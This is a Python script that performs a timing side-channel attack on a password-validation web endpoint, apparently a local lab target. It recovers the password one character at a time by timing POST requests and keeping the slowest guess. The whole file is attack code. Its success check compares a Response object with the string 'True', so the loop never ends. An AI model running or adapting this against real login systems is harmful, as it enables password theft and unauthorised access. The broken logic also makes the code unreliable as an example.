import time
import requests 
import random

URL = "http://127.0.0.1:5000/validate_password"



char_time_index = []
validated_chars = ""
last_validated_char_number = 0
brutforce_password = ""
char_index = 0
char_list = list('_abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()')


while True:
    for char_index in range(0, len(char_list)):
        brutforce_password = validated_chars + char_list[char_index]
        time_start = time.perf_counter_ns()
        response = requests.post(URL, json={"user_input": brutforce_password})
        time_end = time.perf_counter_ns()
        run_time = time_end - time_start
        char_time_index.append(run_time)

    selected_char_index = char_time_index.index(max(char_time_index))
    validated_chars += char_list[selected_char_index]
    char_index += 1
    char_time_index = []
    if response == "True":
        print("Password found: ", brutforce_password)
        break   
    else:
        print("Found so far: ", validated_chars)
